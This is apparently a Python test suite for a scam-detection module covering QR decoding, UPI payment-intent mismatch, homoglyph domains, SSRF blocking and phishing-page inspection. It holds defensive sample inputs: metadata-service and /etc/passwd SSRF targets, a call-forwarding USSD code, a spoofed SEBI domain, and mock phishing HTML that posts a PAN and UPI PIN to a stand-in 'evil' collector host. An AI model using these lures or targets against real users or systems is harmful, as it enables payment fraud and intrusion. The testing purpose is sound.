"""
test_module3.py
===============
Offline unit and integration test suite for Layer 2 Module 3.
Generates real synthetic QR PNGs using OpenCV (no external QR library required)
and uses mocked DNS resolvers and HTTP fetchers for deterministic offline runs.
"""

from __future__ import annotations

import asyncio
import unittest

import cv2
import numpy as np

from layer2.module3.context_checker import evaluate_qr_context_mismatch
from layer2.module3.payload_classifier import classify_qr_payload
from layer2.module3.pipeline import LinkQrPaymentPipeline
from layer2.module3.qr_decoder import decode_qr_from_bytes
from layer2.module3.ssrf_guard import validate_url_safe
from layer2.module3.url_analyzer import evaluate_url_static
from layer2.module3.webpage_inspector import inspect_html_content, trace_and_inspect_url


def make_qr_png_bytes(payload: str, invert: bool = False) -> bytes:
    """Create a real QR code PNG in memory using OpenCV's built-in QRCodeEncoder."""
    encoder = cv2.QRCodeEncoder.create()
    matrix = encoder.encode(payload)
    padded = cv2.copyMakeBorder(matrix, 6, 6, 6, 6, cv2.BORDER_CONSTANT, value=255)
    resized = cv2.resize(padded, (0, 0), fx=8, fy=8, interpolation=cv2.INTER_NEAREST)
    if invert:
        resized = cv2.bitwise_not(resized)
    ok, buf = cv2.imencode(".png", resized)
    assert ok, "Failed to encode synthetic QR image"
    return buf.tobytes()


class TestModule3LinkQrPayment(unittest.TestCase):
    def test_qr_decode_standard_and_inverted(self):
        payload = "upi://pay?pa=refunddesk@okaxis&pn=SEBI%20Refund&am=5000&cu=INR"
        for inv in (False, True):
            png_bytes = make_qr_png_bytes(payload, invert=inv)
            decoded = decode_qr_from_bytes(png_bytes)
            self.assertTrue(len(decoded) >= 1, f"Failed to decode QR (invert={inv})")
            self.assertEqual(decoded[0].raw_payload, payload)

    def test_upi_refund_vs_pay_mismatch(self):
        payload = "upi://pay?pa=helpline.refund@okaxis&pn=Refund%20Cell&am=4999&cu=INR"
        ptype, pinfo, urls = classify_qr_payload(payload)
        self.assertEqual(ptype, "payment_intent")
        self.assertIsNotNone(pinfo)
        self.assertEqual(pinfo.vpa, "helpline.refund@okaxis")
        self.assertEqual(pinfo.amount, 4999.0)
        self.assertEqual(urls, [])

        score, reasons = evaluate_qr_context_mismatch(
            raw_payload=payload,
            payload_type=ptype,
            payment_intent=pinfo,
            context_text="Congratulations! Scan this SEBI QR code and enter UPI PIN to receive your Rs 4999 refund.",
        )
        self.assertGreaterEqual(score, 0.90)
        self.assertTrue(any("CRITICAL MISMATCH" in r for r in reasons))

    def test_ussd_call_forwarding_qr_blocked(self):
        payload = "tel:*401*9876543210#"
        ptype, pinfo, _ = classify_qr_payload(payload)
        self.assertEqual(ptype, "phone")
        score, reasons = evaluate_qr_context_mismatch(payload, ptype, pinfo, "Dial to activate KYC")
        self.assertGreaterEqual(score, 0.90)
        self.assertTrue(any("call-forwarding" in r.lower() for r in reasons))

    def test_unicode_cyrillic_homoglyph_and_punycode(self):
        # Cyrillic 'е' (е) in sеbi.gov.in
        cyrillic_url = "https://sеbi.gov.in/kyc"
        ev = evaluate_url_static(cyrillic_url)
        self.assertTrue(ev.is_homoglyph)
        self.assertEqual(ev.target_spoofed, "sebi.gov.in")
        self.assertGreaterEqual(ev.score, 0.90)

        # Punycode version of Cyrillic sеbi.gov.in
        punycode_host = "sеbi.gov.in".encode("idna").decode("ascii")
        ev_puny = evaluate_url_static(f"https://{punycode_host}/verify")
        self.assertTrue(ev_puny.is_punycode)
        self.assertTrue(ev_puny.is_homoglyph)
        self.assertEqual(ev_puny.target_spoofed, "sebi.gov.in")

    def test_legitimate_domains_remain_low_risk(self):
        for safe_url in (
            "https://www.sebi.gov.in/circulars",
            "https://api.zerodha.com/v2/portfolio",
            "https://scores.sebi.gov.in/Welcome.html",
        ):
            ev = evaluate_url_static(safe_url)
            self.assertFalse(ev.is_typosquat, safe_url)
            self.assertFalse(ev.is_homoglyph, safe_url)
            self.assertLess(ev.score, 0.20, safe_url)

    def test_ssrf_guard_blocks_internal_and_metadata(self):
        self.assertFalse(validate_url_safe("http://127.0.0.1/admin").is_safe)
        self.assertFalse(validate_url_safe("http://169.254.169.254/latest/meta-data/").is_safe)
        self.assertFalse(validate_url_safe("http://localhost:8000/internal").is_safe)
        self.assertFalse(validate_url_safe("file:///etc/passwd").is_safe)
        self.assertFalse(validate_url_safe("https://user:pass@sebi.gov.in/").is_safe)

        # DNS rebinding / private IP resolution block
        fake_private_dns = lambda host, port: ["10.0.0.12"]
        res = validate_url_safe("https://evil-internal.example.com/", resolver=fake_private_dns)
        self.assertFalse(res.is_safe)
        self.assertIn("private", (res.reason or "").lower())

        # Public IP passes
        fake_public_dns = lambda host, port: ["93.184.216.34"]
        ok_res = validate_url_safe("https://example.com/", resolver=fake_public_dns)
        self.assertTrue(ok_res.is_safe)

    def test_bounded_redirect_and_credential_prompt_inspection(self):
        fake_dns = lambda host, port: ["93.184.216.34"]

        async def mock_fetcher(url: str):
            if "bit.ly" in url:
                return 302, {"Location": "https://sebi-kyc-verify.xyz/login"}, b""
            html = b"""
            <html><head><title>SEBI Urgent KYC Verification</title></head>
            <body>
              <form action="https://collector.evil.xyz/steal" method="POST">
                <label>Enter PAN Number and OTP</label>
                <input type="text" name="pan_number" />
                <input type="password" name="upi_pin" placeholder="Enter UPI PIN" />
              </form>
            </body></html>
            """
            return 200, {"Content-Type": "text/html; charset=utf-8"}, html

        res = asyncio.run(
            trace_and_inspect_url(
                "https://bit.ly/sebi-kyc",
                resolver=fake_dns,
                fetcher=mock_fetcher,
            )
        )
        self.assertEqual(res.fetch_status, "fetched")
        self.assertEqual(res.final_url, "https://sebi-kyc-verify.xyz/login")
        self.assertEqual(len(res.redirect_path), 2)
        self.assertIsNotNone(res.prompt_evidence)
        self.assertTrue(res.prompt_evidence.has_password_field)
        self.assertTrue(res.prompt_evidence.has_otp_pin_prompt)
        self.assertTrue(res.prompt_evidence.has_kyc_id_prompt)
        self.assertEqual(res.prompt_evidence.external_form_actions, ["https://collector.evil.xyz/steal"])

    def test_redirect_to_localhost_blocked_mid_chain(self):
        def mixed_dns(host: str, port: int):
            if "internal" in host:
                return ["127.0.0.1"]
            return ["93.184.216.34"]

        async def redirect_to_internal(url: str):
            return 302, {"Location": "http://internal.evil.com/secret"}, b""

        res = asyncio.run(
            trace_and_inspect_url(
                "https://bit.ly/bounce",
                resolver=mixed_dns,
                fetcher=redirect_to_internal,
            )
        )
        self.assertEqual(res.fetch_status, "blocked_ssrf")
        self.assertEqual(len(res.redirect_path), 2)
        self.assertIsNotNone(res.redirect_path[1].blocked_reason)

    def test_captcha_gate_flagged_not_bypassed(self):
        ev = inspect_html_content(
            '<html><body><div class="g-recaptcha">Verify you are human</div></body></html>',
            "https://example.com/check",
        )
        self.assertTrue(ev.has_captcha_gate)

    def test_full_pipeline_quishing_qr_end_to_end(self):
        qr_bytes = make_qr_png_bytes("https://bit.ly/sebi-refund")
        fake_dns = lambda host, port: ["93.184.216.34"]

        async def mock_fetcher(url: str):
            if "bit.ly" in url:
                return 302, {"Location": "https://sebii.gov.in/kyc-refund"}, b""
            return (
                200,
                {"Content-Type": "text/html"},
                b"<html><body><form><input type='password' name='otp' placeholder='Enter OTP'/></form></body></html>",
            )

        pipe = LinkQrPaymentPipeline()
        out = asyncio.run(
            pipe.analyze(
                image_bytes=qr_bytes,
                text="SEBI official notice: scan QR to claim your Rs 2,500 refund immediately.",
                run_ocr_on_image=False,
                fetch_webpages=True,
                lookup_domain_age=False,
                resolver=fake_dns,
                fetcher=mock_fetcher,
            )
        )
        self.assertTrue(out.qr_analysis.qr_detected)
        self.assertGreaterEqual(out.url_risk_score, 0.85)
        self.assertGreaterEqual(out.qr_mismatch_score, 0.70)
        self.assertEqual(len(out.url_analyses), 1)
        self.assertEqual(out.url_analyses[0].final_url, "https://sebii.gov.in/kyc-refund")
        self.assertTrue(out.url_analyses[0].is_typosquat)


    def test_bharatqr_emvco_and_amount_mismatch(self):
        # Minimal EMVCo / BharatQR TLV payload with merchant name & INR 5000 amount (tag 54)
        emv = "00020101021226240006in.org0110pay@okaxis520400005303356540450005910FakeRefund6304ABCD"
        ptype, pinfo, _ = classify_qr_payload(emv)
        self.assertEqual(ptype, "payment_intent")
        self.assertIsNotNone(pinfo)
        self.assertEqual(pinfo.amount, 5000.0)
        score, reasons = evaluate_qr_context_mismatch(
            emv, ptype, pinfo, context_text="Verify account with Rs 1 refundable charge to get cashback."
        )
        self.assertGreaterEqual(score, 0.90)
        self.assertTrue(any("amount mismatch" in r.lower() for r in reasons))

    def test_hosted_phishing_platform_detection(self):
        ev = evaluate_url_static("https://docs.google.com/forms/d/e/sebi-kyc-otp-verify/viewform")
        self.assertTrue(ev.is_hosted_phishing_platform)
        self.assertGreaterEqual(ev.score, 0.65)


if __name__ == "__main__":
    unittest.main()
